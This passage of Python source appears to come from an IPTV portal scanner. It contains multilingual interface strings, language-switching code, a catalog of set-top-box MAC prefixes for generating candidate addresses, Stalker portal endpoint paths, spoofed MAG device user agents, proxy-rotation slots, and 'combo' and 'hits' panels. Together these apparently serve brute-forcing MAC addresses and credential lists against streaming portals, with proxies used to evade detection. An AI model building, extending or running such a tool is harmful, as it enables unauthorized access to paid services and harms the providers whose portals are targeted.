        'panel_scan_settings': '▐ ⚙ SCAN SETTINGS · ENGINE · THREADS · TOGGLES ▌',
        'panel_scan_settings_c': ' ⚙ SCAN SETTINGS · ENGINE · THREADS · TOGGLES ',
        'panel_combos_elite': '▐ 📂 COMBOS · ALPHA · BRAVO · CHARLIE ▌',
        'panel_radar_elite': '▐ 🎯 HEX RADAR // LIVE ▌',
        'panel_scan_metrics': '▐ 📊 SCAN METRICS ▌',
        'panel_per_portal_stats': '▐ 📊 PER-PORTAL STATS ▌',
        'panel_live_feed': '▐ 📡 LIVE FEED ▌',
        'panel_m3u_hits_elite': '▐ 📺 M3U HITS ▌',
        'panel_mac_hits_elite': '▐ 🪖 MAC HITS ▌',
        'panel_errors_elite': '▐ ⚠ ERRORS ▌',
        'btn_port_scan_elite': '🔍 PORT SCAN',
        'btn_auto_combo_elite': '🎯 AUTO COMBO',
        'btn_apply_elite': '⚙ APPLY',
        'btn_wizard_elite': '🎓 WIZARD',
        'btn_update_elite': '🔄 UPDATE',
        'btn_mute_elite': '🔇 MUTE',
        'btn_clear_elite': '✖ CLEAR',
        'btn_exit_elite': '❌ EXIT',
        'btn_hits_elite': '📁 M3U HITS',
        'btn_mac_elite': '🪖 MAC HITS',
        'btn_tools_elite': '🛠 TOOLS',
        'btn_settings_elite': '⚙ SETTINGS',
        'btn_log_elite': '📤 LOG',
        'btn_fire_elite': '▶ FIRE',
        'btn_standby_elite': '⏸ STANDBY',
        'btn_abort_elite': '⏹ ABORT',
        'btn_resume_elite': '▶ RESUME',
    },
    'de': {
        'panel_scanner_identity': '▐ 🪪 SCANNER-IDENTITÄT · SPRACHE ▌',
        'panel_scanner_identity_c': ' 🪪 SCANNER-IDENTITÄT · SPRACHE ',
        'panel_targets_dns_cf': '▐ 🎯 ZIELE · DNS · CLOUDFLARE-PRÜFUNG ▌',
        'panel_proxy_manager': '▐ 🌐 PROXY-VERWALTUNG · ABRUFEN · PRÜFEN ▌',
        'panel_mac_generator': '▐ 🪖 MAC-GENERATOR · MODUS · ZIEL · OUIs ▌',
        'panel_mac_types': '📋 MAC-TYPEN · OUIs (klicken)',
        'panel_mac_path': '▐ 🪖 MAC-PFAD / STALKER ▌',
        'panel_proxy_slots_elite': '▐ 🎖 PROXY-SLOTS · 5 NIGHTFALL-KNOTEN ▌',
        'panel_proxy_slots_elite_c': ' 🎖 PROXY-SLOTS · 5 NIGHTFALL-KNOTEN ',
        'panel_virtual_vpn': '▐ 🛡 VIRTUELLES VPN · LÄNDERTUNNEL ▌',
        'panel_virtual_vpn_c': ' 🛡 VIRTUELLES VPN · LÄNDERTUNNEL ',
        'panel_mac_combos_elite': '▐ 🪖 MAC-COMBOS · APEX · TITAN · OMEGA ▌',
        'panel_mac_combos_elite_c': ' 🪖 MAC-COMBOS · APEX · TITAN · OMEGA ',
        'panel_scan_settings': '▐ ⚙ SCAN-EINSTELLUNGEN · MOTOR · THREADS ▌',
        'panel_scan_settings_c': ' ⚙ SCAN-EINSTELLUNGEN · MOTOR · THREADS ',
        'panel_combos_elite': '▐ 📂 COMBOS · ALPHA · BRAVO · CHARLIE ▌',
        'panel_radar_elite': '▐ 🎯 HEX-RADAR // LIVE ▌',
        'panel_scan_metrics': '▐ 📊 SCAN-METRIKEN ▌',
        'panel_per_portal_stats': '▐ 📊 STATISTIK PRO PORTAL ▌',
        'panel_live_feed': '▐ 📡 LIVE-FEED ▌',
        'panel_m3u_hits_elite': '▐ 📺 M3U-TREFFER ▌',
        'panel_mac_hits_elite': '▐ 🪖 MAC-TREFFER ▌',
        'panel_errors_elite': '▐ ⚠ FEHLER ▌',
        'btn_port_scan_elite': '🔍 PORT-SCAN',
        'btn_auto_combo_elite': '🎯 AUTO-COMBO',
        'btn_apply_elite': '⚙ ANWENDEN',
        'btn_wizard_elite': '🎓 ASSISTENT',
        'btn_update_elite': '🔄 UPDATE',
        'btn_mute_elite': '🔇 STUMM',
        'btn_clear_elite': '✖ LÖSCHEN',
        'btn_exit_elite': '❌ BEENDEN',
        'btn_hits_elite': '📁 M3U-TREFFER',
        'btn_mac_elite': '🪖 MAC-TREFFER',
        'btn_tools_elite': '🛠 WERKZEUGE',
        'btn_settings_elite': '⚙ EINSTELLUNGEN',
        'btn_log_elite': '📤 LOG',
        'btn_fire_elite': '▶ FEUER',
        'btn_standby_elite': '⏸ BEREIT',
        'btn_abort_elite': '⏹ ABBRUCH',
        'btn_resume_elite': '▶ FORTSETZEN',
    },
    'es': {
        'panel_scanner_identity': '▐ 🪪 IDENTIDAD · IDIOMA ▌',
        'panel_scanner_identity_c': ' 🪪 IDENTIDAD · IDIOMA ',
        'panel_targets_dns_cf': '▐ 🎯 OBJETIVOS · DNS · CLOUDFLARE ▌',
        'panel_proxy_manager': '▐ 🌐 GESTOR PROXY · OBTENER · VALIDAR ▌',
        'panel_mac_generator': '▐ 🪖 GENERADOR MAC · MODO · OBJETIVO ▌',
        'panel_mac_types': '📋 TIPOS DE MAC · OUIs (clic)',
        'panel_mac_path': '▐ 🪖 RUTA MAC / STALKER ▌',
        'panel_proxy_slots_elite': '▐ 🎖 SLOTS PROXY · 5 NODOS NIGHTFALL ▌',
        'panel_proxy_slots_elite_c': ' 🎖 SLOTS PROXY · 5 NODOS NIGHTFALL ',
        'panel_virtual_vpn': '▐ 🛡 VPN VIRTUAL · TÚNEL DE PAÍS ▌',
        'panel_virtual_vpn_c': ' 🛡 VPN VIRTUAL · TÚNEL DE PAÍS ',
        'panel_mac_combos_elite': '▐ 🪖 COMBOS MAC · APEX · TITAN · OMEGA ▌',
        'panel_mac_combos_elite_c': ' 🪖 COMBOS MAC · APEX · TITAN · OMEGA ',
        'panel_scan_settings': '▐ ⚙ AJUSTES DE ESCANEO · HILOS ▌',
        'panel_scan_settings_c': ' ⚙ AJUSTES DE ESCANEO · HILOS ',
        'panel_combos_elite': '▐ 📂 COMBOS · ALFA · BRAVO · CHARLIE ▌',
        'panel_radar_elite': '▐ 🎯 RADAR HEX // EN VIVO ▌',
        'panel_scan_metrics': '▐ 📊 MÉTRICAS DE ESCANEO ▌',
        'panel_per_portal_stats': '▐ 📊 ESTADÍSTICAS POR PORTAL ▌',
        'panel_live_feed': '▐ 📡 FEED EN VIVO ▌',
        'panel_m3u_hits_elite': '▐ 📺 ÉXITOS M3U ▌',
        'panel_mac_hits_elite': '▐ 🪖 ÉXITOS MAC ▌',
        'panel_errors_elite': '▐ ⚠ ERRORES ▌',
        'btn_port_scan_elite': '🔍 ESCANEO PUERTOS',
        'btn_auto_combo_elite': '🎯 AUTO COMBO',
        'btn_apply_elite': '⚙ APLICAR',
        'btn_wizard_elite': '🎓 ASISTENTE',
        'btn_update_elite': '🔄 ACTUALIZAR',
        'btn_mute_elite': '🔇 SILENCIO',
        'btn_clear_elite': '✖ LIMPIAR',
        'btn_exit_elite': '❌ SALIR',
        'btn_hits_elite': '📁 ÉXITOS M3U',
        'btn_mac_elite': '🪖 ÉXITOS MAC',
        'btn_tools_elite': '🛠 HERRAMIENTAS',
        'btn_settings_elite': '⚙ AJUSTES',
        'btn_log_elite': '📤 REGISTRO',
        'btn_fire_elite': '▶ FUEGO',
        'btn_standby_elite': '⏸ ESPERA',
        'btn_abort_elite': '⏹ ABORTAR',
        'btn_resume_elite': '▶ REANUDAR',
    },
    'ar': {
        'panel_scanner_identity': '▐ 🪪 الهوية · اللغة ▌',
        'panel_scanner_identity_c': ' 🪪 الهوية · اللغة ',
        'panel_targets_dns_cf': '▐ 🎯 الأهداف · DNS · CLOUDFLARE ▌',
        'panel_proxy_manager': '▐ 🌐 مدير البروكسي · جلب · تحقق ▌',
        'panel_mac_generator': '▐ 🪖 مولّد MAC · الوضع · الهدف ▌',
        'panel_mac_types': '📋 أنواع MAC · OUIs (انقر)',
        'panel_mac_path': '▐ 🪖 مسار MAC / STALKER ▌',
        'panel_proxy_slots_elite': '▐ 🎖 خانات البروكسي · 5 عقد ▌',
        'panel_proxy_slots_elite_c': ' 🎖 خانات البروكسي · 5 عقد ',
        'panel_virtual_vpn': '▐ 🛡 VPN افتراضي · نفق الدولة ▌',
        'panel_virtual_vpn_c': ' 🛡 VPN افتراضي · نفق الدولة ',
        'panel_mac_combos_elite': '▐ 🪖 كومبوات MAC · APEX · TITAN · OMEGA ▌',
        'panel_mac_combos_elite_c': ' 🪖 كومبوات MAC · APEX · TITAN · OMEGA ',
        'panel_scan_settings': '▐ ⚙ إعدادات المسح · المحرك · الخيوط ▌',
        'panel_scan_settings_c': ' ⚙ إعدادات المسح · المحرك · الخيوط ',
        'panel_combos_elite': '▐ 📂 كومبو · ألفا · برافو · تشارلي ▌',
        'panel_radar_elite': '▐ 🎯 رادار سداسي // مباشر ▌',
        'panel_scan_metrics': '▐ 📊 مقاييس المسح ▌',
        'panel_per_portal_stats': '▐ 📊 إحصائيات لكل بوابة ▌',
        'panel_live_feed': '▐ 📡 بث مباشر ▌',
        'panel_m3u_hits_elite': '▐ 📺 إصابات M3U ▌',
        'panel_mac_hits_elite': '▐ 🪖 إصابات MAC ▌',
        'panel_errors_elite': '▐ ⚠ أخطاء ▌',
        'btn_port_scan_elite': '🔍 مسح المنافذ',
        'btn_auto_combo_elite': '🎯 تلقائي',
        'btn_apply_elite': '⚙ تطبيق',
        'btn_wizard_elite': '🎓 معالج',
        'btn_update_elite': '🔄 تحديث',
        'btn_mute_elite': '🔇 كتم',
        'btn_clear_elite': '✖ مسح',
        'btn_exit_elite': '❌ خروج',
        'btn_hits_elite': '📁 إصابات M3U',
        'btn_mac_elite': '🪖 إصابات MAC',
        'btn_tools_elite': '🛠 أدوات',
        'btn_settings_elite': '⚙ إعدادات',
        'btn_log_elite': '📤 سجل',
        'btn_fire_elite': '▶ إطلاق',
        'btn_standby_elite': '⏸ استعداد',
        'btn_abort_elite': '⏹ إلغاء',
        'btn_resume_elite': '▶ استئناف',
    },
    'tr': {
        'panel_scanner_identity': '▐ 🪪 TARAYICI KİMLİĞİ · DİL ▌',
        'panel_scanner_identity_c': ' 🪪 TARAYICI KİMLİĞİ · DİL ',
        'panel_targets_dns_cf': '▐ 🎯 HEDEFLER · DNS · CLOUDFLARE ▌',
        'panel_proxy_manager': '▐ 🌐 PROXY YÖNETİCİSİ · GETİR · DOĞRULA ▌',
        'panel_mac_generator': '▐ 🪖 MAC ÜRETİCİ · MOD · HEDEF ▌',
        'panel_mac_types': '📋 MAC TÜRLERİ · OUIs (tıkla)',
        'panel_mac_path': '▐ 🪖 MAC YOLU / STALKER ▌',
        'panel_proxy_slots_elite': '▐ 🎖 PROXY YUVALARI · 5 DÜĞÜM ▌',
        'panel_proxy_slots_elite_c': ' 🎖 PROXY YUVALARI · 5 DÜĞÜM ',
        'panel_virtual_vpn': '▐ 🛡 SANAL VPN · ÜLKE TÜNELİ ▌',
        'panel_virtual_vpn_c': ' 🛡 SANAL VPN · ÜLKE TÜNELİ ',
        'panel_mac_combos_elite': '▐ 🪖 MAC COMBO · APEX · TITAN · OMEGA ▌',
        'panel_mac_combos_elite_c': ' 🪖 MAC COMBO · APEX · TITAN · OMEGA ',
        'panel_scan_settings': '▐ ⚙ TARAMA AYARLARI · MOTOR · İŞ PARÇACIKLARI ▌',
        'panel_scan_settings_c': ' ⚙ TARAMA AYARLARI · MOTOR · İŞ PARÇACIKLARI ',
        'panel_combos_elite': '▐ 📂 COMBO · ALFA · BRAVO · CHARLIE ▌',
        'panel_radar_elite': '▐ 🎯 ALTIGEN RADAR // CANLI ▌',
        'panel_scan_metrics': '▐ 📊 TARAMA METRİKLERİ ▌',
        'panel_per_portal_stats': '▐ 📊 PORTAL BAŞINA İSTATİSTİK ▌',
        'panel_live_feed': '▐ 📡 CANLI AKIŞ ▌',
        'panel_m3u_hits_elite': '▐ 📺 M3U İSABETLERİ ▌',
        'panel_mac_hits_elite': '▐ 🪖 MAC İSABETLERİ ▌',
        'panel_errors_elite': '▐ ⚠ HATALAR ▌',
        'btn_port_scan_elite': '🔍 PORT TARA',
        'btn_auto_combo_elite': '🎯 OTOMATİK',
        'btn_apply_elite': '⚙ UYGULA',
        'btn_wizard_elite': '🎓 SİHİRBAZ',
        'btn_update_elite': '🔄 GÜNCELLE',
        'btn_mute_elite': '🔇 SESSİZ',
        'btn_clear_elite': '✖ TEMİZLE',
        'btn_exit_elite': '❌ ÇIKIŞ',
        'btn_hits_elite': '📁 M3U İSABETLER',
        'btn_mac_elite': '🪖 MAC İSABETLER',
        'btn_tools_elite': '🛠 ARAÇLAR',
        'btn_settings_elite': '⚙ AYARLAR',
        'btn_log_elite': '📤 LOG',
        'btn_fire_elite': '▶ ATEŞ',
        'btn_standby_elite': '⏸ BEKLE',
        'btn_abort_elite': '⏹ İPTAL',
        'btn_resume_elite': '▶ DEVAM',
    },
}
for _code, _dict in _I18N_ELITE.items():
    try:
        _TRANSLATIONS.setdefault(_code, {}).update(_dict)
    except Exception:
        pass


# ══════════════════════════════════════════════════════════════════
#  FRENCH (Français) — 6th language
# ══════════════════════════════════════════════════════════════════
if 'Français' not in LANGUAGES:
    LANGUAGES.append('Français')
LANG_CODES['Français'] = 'fr'
_TRANSLATIONS.setdefault('fr', {}).update({
    'fire': '▶ FEU', 'standby': '⏸ ATTENTE', 'abort': '⏹ ANNULER', 'resume': '▶▶ REPRENDRE',
    'open_hits': '📁 OUVRIR SUCCÈS', 'mac_hits': '🪖 SUCCÈS MAC', 'export_log': '📤 EXPORT LOG',
    'port_scan': '🔍 SCAN PORTS', 'auto_combo': '🎯 COMBO AUTO', 'apply': '⚙ APPLIQUER',
    'update': '🔄 METTRE À JOUR', 'mute': '🔇 MUET', 'unmute': '🔊 SON',
    'clear': '✖ EFFACER', 'exit': '🚪 SORTIR',
    'mission_control': '🎯 CONTRÔLE MISSION', 'target_portal': 'PORTAIL CIBLE / HÔTE',
    'check_enemy': '⚡ VÉRIFIER STATUT (DNS)', 'settings': '⚙ PARAMÈTRES',
    'combo_teams': '✚ ÉQUIPES COMBO', 'saved_servers': '📚 SERVEURS SAUVEGARDÉS',
    'proxy_slots': '🎖 EMPLACEMENTS PROXY', 'converter': '🔄 CONVERTISSEUR MAC ↔ M3U',
    'stealth_assets': '🛰 ACTIFS FURTIFS', 'cloudscraper': '☁ CLOUDSCRAPER',
    'm3u_checker': '🔍 VÉRIFICATEUR M3U + DNS', 'battle_stats': '📊 STATISTIQUES',
    'radar': '🎯 RADAR DE CHASSE — EN DIRECT', 'scan_progress': '📡 PROGRESSION DU SCAN',
    'battle_log': '📡 JOURNAL DE COMBAT', 'combo_live': '🎯 COMBO EN DIRECT',
    'mac_live': '🪖 MAC EN DIRECT', 'live_errors': '⚠ ERREURS EN DIRECT', 'orders': '🎖 ORDRES',
    'hits': 'ENNEMIS TROUVÉS', 'checked': 'CIBLES VÉRIFIÉES', 'errors': 'ERREURS',
    'status_code': 'CODE STATUT', 'current': 'ACTUEL', 'uptime': 'TEMPS ACTIF',
    'cpm': 'VÉRIFICATIONS PAR MINUTE', 'progress': 'PROGRESSION', 'scan_mode': 'MODE DE SCAN',
    'soldiers': 'SOLDATS (THREADS)', 'hit_limit': 'LIMITE (0 = ILLIMITÉ)',
    'delay': 'DÉLAI (ms)', 'user_name': 'NOM DU SCANNER', 'language': 'LANGUE',
    'mac_types': 'TYPES DE MAC', 'mac_paths': 'CHEMINS MAC',
    'live_threads': 'THREADS EN DIRECT', 'live_delay': 'DÉLAI EN DIRECT (ms)',
    'dns_panel_a': '🎯 CIBLE A (DNS / M3U)', 'dns_panel_b': '🎯 CIBLE B (DNS / MAC)',
    'save_current': '★ SAUVEGARDER', 'refresh': '↻ ACTUALISER', 'delete': '✖ SUPPRIMER',
    'load': '⤓ CHARGER', 'status_online': 'EN LIGNE', 'status_offline': 'HORS LIGNE',
    'status_unknown': 'INCONNU', 'scan_this': 'SCANNER CECI', 'new_dns': 'NOUVEAU DNS',
    'vpn': '🛡 VPN VIRTUEL (tunnel pays)', 'wizard': '🎓 ASSISTANT',
    'compact': '📦 SUCCÈS COMPACTS (compteurs + drapeaux uniquement)',
    'mac_combo_teams': '🪖 ÉQUIPES COMBO MAC',
    'panel_scanner_identity': '▐ 🪪 IDENTITÉ · LANGUE ▌',
    'panel_targets_dns_cf': '▐ 🎯 CIBLES · DNS · VÉRIFICATION CLOUDFLARE ▌',
    'panel_proxy_manager': '▐ 🌐 GESTIONNAIRE PROXY · RÉCUPÉRER · VALIDER · ÉLAGUER ▌',
    'panel_mac_generator': '▐ 🪖 GÉNÉRATEUR MAC · MODE · CIBLE · OUIs ▌',
    'panel_mac_types': '📋 TYPES DE MAC · OUIs (cliquez)',
    'panel_mac_path': '▐ 🪖 CHEMIN MAC / STALKER ▌',
    'panel_proxy_slots_elite': '▐ 🎖 EMPLACEMENTS PROXY · 5 NŒUDS NIGHTFALL ▌',
    'panel_proxy_slots_elite_c': ' 🎖 EMPLACEMENTS PROXY · 5 NŒUDS NIGHTFALL ',
    'panel_virtual_vpn': '▐ 🛡 VPN VIRTUEL · TUNNEL PAYS ▌',
    'panel_virtual_vpn_c': ' 🛡 VPN VIRTUEL · TUNNEL PAYS ',
    'panel_mac_combos_elite': '▐ 🪖 COMBOS MAC · APEX · TITAN · OMEGA ▌',
    'panel_mac_combos_elite_c': ' 🪖 COMBOS MAC · APEX · TITAN · OMEGA ',
    'panel_scan_settings': '▐ ⚙ PARAMÈTRES DE SCAN · MOTEUR · THREADS ▌',
    'panel_scan_settings_c': ' ⚙ PARAMÈTRES DE SCAN · MOTEUR · THREADS ',
    'panel_combos_elite': '▐ 📂 COMBOS · ALPHA · BRAVO · CHARLIE ▌',
    'panel_radar_elite': '▐ 🎯 RADAR HEX // EN DIRECT ▌',
    'panel_scan_metrics': '▐ 📊 MÉTRIQUES DE SCAN ▌',
    'panel_per_portal_stats': '▐ 📊 STATISTIQUES PAR PORTAIL ▌',
    'panel_live_feed': '▐ 📡 FLUX EN DIRECT ▌',
    'panel_m3u_hits_elite': '▐ 📺 SUCCÈS M3U ▌',
    'panel_mac_hits_elite': '▐ 🪖 SUCCÈS MAC ▌',
    'panel_errors_elite': '▐ ⚠ ERREURS ▌',
    'btn_mac_elite': '🪖 SUCCÈS MAC', 'btn_port_scan_elite': '🔍 SCAN PORTS', 'btn_auto_combo_elite': '🎯 COMBO AUTO',
    'btn_apply_elite': '⚙ APPLIQUER', 'btn_wizard_elite': '🎓 ASSISTANT', 'btn_update_elite': '🔄 MÀJ',
    'btn_mute_elite': '🔇 MUET', 'btn_clear_elite': '✖ EFFACER', 'btn_exit_elite': '❌ SORTIR',
    'btn_hits_elite': '📁 SUCCÈS M3U', 'btn_tools_elite': '🛠 OUTILS',
    'btn_settings_elite': '⚙ PARAMÈTRES', 'btn_log_elite': '📤 LOG', 'btn_fire_elite': '▶ FEU',
    'btn_standby_elite': '⏸ ATTENTE', 'btn_abort_elite': '⏹ ANNULER', 'btn_resume_elite': '▶ REPRENDRE',
})


def _(key, default=None):
    try:
        code = LANG_CODES.get(LANGUAGES[_LANG_IDX[0]], 'en')
        return _TRANSLATIONS.get(code, {}).get(key,
                                               _TRANSLATIONS['en'].get(key, default if default is not None else key))
    except Exception:
        return default if default is not None else key


# ── PATCH v3.3.5 — LIVE LANGUAGE REGISTRY (StringVar + widget aware) ──
_LABEL_REGISTRY = {}
_VAR_REGISTRY = {}


def reg_label(key, obj):
    try:
        if obj is None:
            return
        _VAR_REGISTRY.setdefault(key, []).append(obj)
    except Exception:
        pass


def register_widget(key, widget):
    try:
        if widget is None:
            return
        _LABEL_REGISTRY.setdefault(key, []).append(widget)
    except Exception:
        pass


def apply_language():
    code = LANG_CODES.get(LANGUAGES[_LANG_IDX[0]], 'en')
    tr = _TRANSLATIONS.get(code, _TRANSLATIONS['en'])

    def _txt(k):
        return tr.get(k, _TRANSLATIONS['en'].get(k, k))
    for key, items in list(_VAR_REGISTRY.items()):
        txt = _txt(key)
        for v in list(items):
            try:
                v.set(txt)
            except Exception:
                pass
    for key, items in list(_LABEL_REGISTRY.items()):
        txt = _txt(key)
        for w in list(items):
            try:
                if hasattr(w, 'configure'):
                    try:
                        w.configure(text=txt)
                    except Exception:
                        try:
                            w.configure(label=txt)
                        except Exception:
                            pass
            except Exception:
                pass
    try:
        with STATE_LOCK:
            STATE['language'] = LANGUAGES[_LANG_IDX[0]]
    except Exception:
        pass


def set_language(idx):
    try:
        i = int(idx)
        if 0 <= i < len(LANGUAGES):
            _LANG_IDX[0] = i
            try:
                apply_language()
            except Exception:
                pass
            return True
    except Exception:
        pass
    return False


def get_language():
    try:
        return LANGUAGES[_LANG_IDX[0]]
    except Exception:
        return 'English'


# ── MAC TYPE CATALOG (expanded — 77+ OUIs) ──
MAC_TYPE_CATALOG = [
    ('00:1A:79', 'MAG 250 Standard'), ('00:1B:79', 'MAG 250 Alt'),
    ('00:1C:19', 'MAG 254 Legacy'), ('00:1E:B8', 'MAG 254 Series'),
    ('00:2A:79', 'MAG 322 Series'), ('00:2B:7F', 'Infomir Alt'),
    ('00:9C:02', 'Broadband STB'), ('00:AB:F2', 'Set-Top Box'),
    ('00:1F:9F', 'Legacy MAG'), ('00:22:6B', 'Set-Top Variant'),
    ('00:26:5A', 'IP-TV Box'), ('00:A1:79', 'MAG 420 Series'),
    ('04:D6:AA', 'Infomir STB'), ('10:27:BE', 'Infomir HD'),
    ('11:33:01', 'Infomir UHD'), ('1A:00:6A', 'Stalker Alt-A'),
    ('1A:00:FB', 'Stalker Alt-B'), ('33:44:CF', 'Kodi/XBMC STB'),
    ('44:55:66', 'Generic STB-1'), ('55:93:EA', 'Hybrid Generic'),
    ('AA:BB:CC', 'Test/Demo'), ('A0:BB:3E', 'Android TV Box'),
    ('D4:CF:F9', 'Linux STB'), ('F0:23:B9', 'MAG 520 Series'),
    ('1C:7E:E5', 'IPTV Android'), ('C4:4E:AC', 'Streamer Box'),
    ('C8:3A:35', 'Streamer Alt'), ('BC:8B:EB', 'Android TV Alt'),
    ('B0:00:00', 'Vendor Reserved'), ('FE:00:00', 'Locally Assigned'),
    ('27:BE:2E', 'User MAC / Custom STB'),
    ('02:0E:CE', 'Android TV Extended'),
    ('00:1D:EC', 'MAG 250 New Batch'),
    ('00:11:5C', 'Infomir Legacy STB'),
    ('00:1A:2B', 'MAG 200 Series'),
    ('00:1C:41', 'Infomir MAG Alt'),
    ('00:88:2B', 'MAG Generic Alt'),
    ('00:88:8A', 'IPTV Next-Gen'),
    ('00:1E:5C', 'IPTV STB-E'),
    ('00:23:6A', 'Smart TV STB'),
    ('00:24:8C', 'Android TV Box Alt'),
    ('00:26:5E', 'IPTV Legacy-S'),
    ('04:3D:56', 'Android STB-S'),
    ('0C:77:1A', 'Android TV-A'),
    ('18:A6:F7', 'Android TV-B'),
    ('20:16:B9', 'Smart Stick'),
    ('24:0A:C4', 'ESP STB'),
    ('2C:30:33', 'TV Box Gen'),
    ('38:B8:EB', 'Media Player'),
    ('40:8D:5C', 'Streaming Box'),
    ('4C:6E:6E', 'IPTV Alt-X'),
    ('50:2B:73', 'Tizen TV'),
    ('54:A0:50', 'Android Media'),
    ('5C:AA:FD', 'IPTV Hybrid'),
    ('60:38:E0', 'Xiaomi TV'),
    ('64:B4:73', 'Xiaomi Alt'),
    ('68:1C:A2', 'Nvidia Shield'),
    ('70:EE:50', 'Samsung TV'),
    ('78:44:76', 'Samsung Alt'),
    ('7C:61:66', 'LG TV'),
    ('84:FC:FE', 'LG Alt'),
    ('8C:3A:E3', 'Amazon FireTV'),
    ('9C:30:5B', 'Roku STB'),
    ('A0:CC:2B', 'Apple TV'),
    ('A4:77:33', 'Apple TV Alt'),
    ('AC:22:0B', 'Google TV'),
    ('B0:D5:9D', 'Google Alt'),
    ('C0:56:27', 'Sony TV'),
    ('D0:03:DF', 'Sony Alt'),
    ('D8:3A:DD', 'Chromecast'),
    ('E4:F0:42', 'Chromecast Alt'),
    ('F0:18:98', 'Apple TV 4K'),
    ('F4:F5:D8', 'Google Chromecast Alt'),
    ('1A:00:00', 'Stalker Alt-C'),
    ('A0:BB:3F', 'Android TV Alt-2'),
    ('B4:E6:2D', 'Infinix STB'),
    ('E0:76:D0', 'AMLogic Box'),
]
# ── PATCH v3.3.5 — MAC OUIs start UNCHECKED (only 2 defaults) ──
DEFAULT_MAC_OUIS = {'00:1A:79', '00:1B:79'}
MAC_OUI_SELECTED = set(DEFAULT_MAC_OUIS)
MAC_OUI_LOCK = _threading.Lock()
HEX_CHARS = "0123456789ABCDEF"

# ── MAC PATH CATALOG ──
MAC_PATH_CATALOG = [
    ('portal.php', 'Standard Portal', 'default'),
    ('server/load.php', 'Stalker Load', 'default'),
    ('c/portal.php', 'XUI Portal', 'default'),
    ('stalker_portal/server/load.php', 'Stalker Full', 'default'),
    ('stalker_portal/server/load.php', 'Stalker Full (old UA)', 'old'),
    ('stalker_portal/server/load.php', 'Stalker Full (MAG UA)', 'mag'),
    ('portal.php', 'Portal (Real Blue UA)', 'realblue'),
    ('portal.php', 'Portal (HTTPS)', 'https'),
    ('stalker_portal/server/load.php', 'Stalker Full (HTTPS)', 'https'),
]
MAC_PATH_SELECTED = {i for i in range(len(MAC_PATH_CATALOG))}
MAC_PATH_LOCK = _threading.Lock()

# ── SAVED SERVERS ──
_SAVED_SERVERS = {'mac': [], 'm3u': []}
_SAVED_SERVERS_LOCK = _threading.Lock()


def _saved_servers_file(kind='mac'):
    try:
        return _C.path.join(base_dir(), f'saved_servers_{kind}.json')
    except Exception:
        return f'saved_servers_{kind}.json'


def _load_saved_servers():
    for kind in ('mac', 'm3u'):
        try:
            p = _saved_servers_file(kind)
            if _C.path.isfile(p):
                with open(p, 'r', encoding='utf-8') as f:
                    data = _json.load(f)
                if isinstance(data, list):
                    _SAVED_SERVERS[kind] = data
        except Exception:
            _SAVED_SERVERS[kind] = []


def _save_saved_servers():
    for kind in ('mac', 'm3u'):
        try:
            with open(_saved_servers_file(kind), 'w', encoding='utf-8') as f:
                _json.dump(_SAVED_SERVERS[kind], f, indent=2)
        except Exception:
            pass


def add_saved_server(kind, host, status='UNKNOWN'):
    host = (
        host or '').strip().lower().replace(
        'http://',
        '').replace(
            'https://',
        '').split('/')[0]
    if not host:
        return False
    with _SAVED_SERVERS_LOCK:
        for s in _SAVED_SERVERS[kind]:
            if s.get('host') == host:
                s['last_seen'] = _time.time()
                s['status'] = status
                _save_saved_servers()
                return True
        _SAVED_SERVERS[kind].append({
            'host': host, 'status': status,
            'added': _time.time(), 'last_seen': _time.time(),
            'hits': 0, 'checked': 0})
    _save_saved_servers()
    return True


def update_saved_server_status(kind, host, status):
    host = (host or '').strip().lower()
    with _SAVED_SERVERS_LOCK:
        for s in _SAVED_SERVERS[kind]:
            if s.get('host') == host:
                s['status'] = status
                s['last_seen'] = _time.time()
                _save_saved_servers()
                return True
    return False


def get_saved_servers(kind):
    with _SAVED_SERVERS_LOCK:
        return list(_SAVED_SERVERS[kind])


def delete_saved_server(kind, host):
    host = (host or '').strip().lower()
    with _SAVED_SERVERS_LOCK:
        before = len(_SAVED_SERVERS[kind])
        _SAVED_SERVERS[kind] = [
            s for s in _SAVED_SERVERS[kind] if s.get('host') != host]
        changed = len(_SAVED_SERVERS[kind]) < before
    if changed:
        _save_saved_servers()
    return changed


try:
    _load_saved_servers()
except Exception:
    pass

# ── PROXY SLOTS (5 military-named) ──
PROXY_SLOT_KEYS = ['recon', 'ghost', 'reaper', 'wraith', 'spectre']
PROXY_SLOT_LABELS = {'recon': 'DUSK', 'ghost': 'UMBRA', 'reaper': 'MIDNIGHT',
                     'wraith': 'ECLIPSE', 'spectre': 'SHADOW'}
_PROXY_SLOTS = {k: [] for k in PROXY_SLOT_KEYS}
_PROXY_SLOTS_LOCK = _threading.Lock()


def load_proxy_slot(slot, path):
    try:
        if slot not in _PROXY_SLOTS:
            return 0
        if not _C.path.isfile(path):
            return 0
        out = []
        with open(path, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                p = _normalize_proxy_line(line.strip())
                if p:
                    out.append(p)
        with _PROXY_SLOTS_LOCK:
            _PROXY_SLOTS[slot] = out
        with _PROXY_LOCK:
            for p in out:
                if p not in _PROXY_LIST:
                    _PROXY_LIST.append(p)
        with STATE_LOCK:
            if _PROXY_LIST:
                STATE['proxy_on'] = True
        return len(out)
    except Exception:
        return 0


def clear_proxy_slot(slot):
    try:
        with _PROXY_SLOTS_LOCK:
            _PROXY_SLOTS[slot] = []
    except Exception:
        pass


MAC_MAG_UAS = [
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 4 rev: 1812 Mobile Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 2 rev: 250 Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG254 stbapp ver: 3 rev: 350 Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG420 stbapp ver: 5 rev: 500 Safari/533.3"]
MAC_SLOT_KEYS = ['phantom', 'viper', 'raptor']
MAC_SLOT_LABELS = {'phantom': 'PHANTOM', 'viper': 'VIPER', 'raptor': 'RAPTOR'}
MAC_SLOT_COLORS = {'phantom': RED, 'viper': BLU, 'raptor': GOLD}
_MAC_SEEN = set()
_MAC_SEEN_LOCK = _threading.Lock()
_MAC_GEN_COUNTER = [0]
# ── PATCH v3.3.6 — raised caps for unlimited generation ──
MAC_QUEUE_SOFT_CAP = 250000
_MAC_SEEN_SOFT_CAP = 50000000
MAC_QUEUE = _queue.Queue()
